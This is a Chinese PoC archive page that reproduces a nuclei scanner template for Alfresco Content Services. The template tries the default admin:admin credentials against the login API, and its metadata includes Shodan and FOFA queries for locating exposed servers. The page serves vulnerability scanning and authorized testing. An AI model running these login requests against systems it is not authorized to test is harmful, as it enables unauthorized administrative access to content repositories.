---
title: 'alfresco-default-login: Alfresco - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: alfresco
product: Alfresco
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alfresco-default-login.yaml
biupoc_url: https://poc.biu.life/ti/YCfBTnM5e62esq-zN-eFPVVH_bDpzIUkwUHCvGJ1yMdE1yo_h0z9US_qOWilY2ApceeLO5SlGwQEKAkjuAeGbz-8XhN1_9ib_cA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alfresco-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/alfresco-default-admin-credentials_29075
- https://support.hyland.com/r/Alfresco/Alfresco-Content-Services/23.3/Alfresco-Content-Services/Administer/Manage-Security/Authorization/Admin-password-in-default-authentication
- https://docs.alfresco.com/content-services/community/admin/admin-console/
- http://www.giuseppeurso.eu/en/alfresco-tips-and-tricks-1-reset-the-admin-password/
- https://github.com/Alfresco/alfresco-docker-installer/issues/69
- https://stackoverflow.com/questions/76350990/alfresco-admin-password-lost-self-hosted-alfresco-community-edition
- https://connect.hyland.com/t5/alfresco-forum/what-is-the-default-password-and-username-for-alfresco-share/m-p/89427
---

# alfresco-default-login: Alfresco - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YCfBTnM5e62esq-zN-eFPVVH_bDpzIUkwUHCvGJ1yMdE1yo_h0z9US_qOWilY2ApceeLO5SlGwQEKAkjuAeGbz-8XhN1_9ib_cA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alfresco
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Alfresco Content Services was found to have been using the default administrator credentials (admin:admin). An attacker could have gained full administrative access to manage content, users, and repository configuration.

## PoC

```yaml
id: alfresco-default-login

info:
  name: Alfresco - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected Alfresco Content Services was found to have been using the default administrator credentials (admin:admin). An attacker could have gained full administrative access to manage content, users, and repository configuration.
  reference:
    - https://docs.alfresco.com/content-services/community/admin/admin-console/
    - https://docs.alfresco.com/community5.0/references/RESTful-RepositoryLoginPost.html
  metadata:
    verified: true
    max-request: 2
    vendor: alfresco
    product: alfresco-content-services
    shodan-query: 'http.title:"Alfresco" http.html:"alfresco"'
    fofa-query: 'title="Alfresco" || body="/share/res/js/alfresco"'
  tags: alfresco,default-login,auth,vuln

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /alfresco/ HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200 || status_code == 302'
          - 'contains_any(body, "Alfresco", "alfresco") || contains_any(to_lower(header), "alfresco", "/share")'
        condition: and

  - raw:
      - |
        POST /alfresco/service/api/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "ticket", "TICKET_")'
        condition: and
# digest: 4b0a004830460221009c4adf804541d95dffc55d6101f59bd97ac324537638ec8924c95de305e92b8802210095896d6fd69e62e97de8ee66ba022b6e6f72357fe5d50460eb66cc77abb1db3e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_alfresco-default-login-alfresco-default-admin-credentials.yaml`](../../pocs/2026/2026_alfresco-default-login-alfresco-default-admin-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/alfresco-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/alfresco-default-admin-credentials_29075
- https://support.hyland.com/r/Alfresco/Alfresco-Content-Services/23.3/Alfresco-Content-Services/Administer/Manage-Security/Authorization/Admin-password-in-default-authentication
- https://docs.alfresco.com/content-services/community/admin/admin-console/
- http://www.giuseppeurso.eu/en/alfresco-tips-and-tricks-1-reset-the-admin-password/
- https://github.com/Alfresco/alfresco-docker-installer/issues/69
- https://stackoverflow.com/questions/76350990/alfresco-admin-password-lost-self-hosted-alfresco-community-edition
- https://connect.hyland.com/t5/alfresco-forum/what-is-the-default-password-and-username-for-alfresco-share/m-p/89427
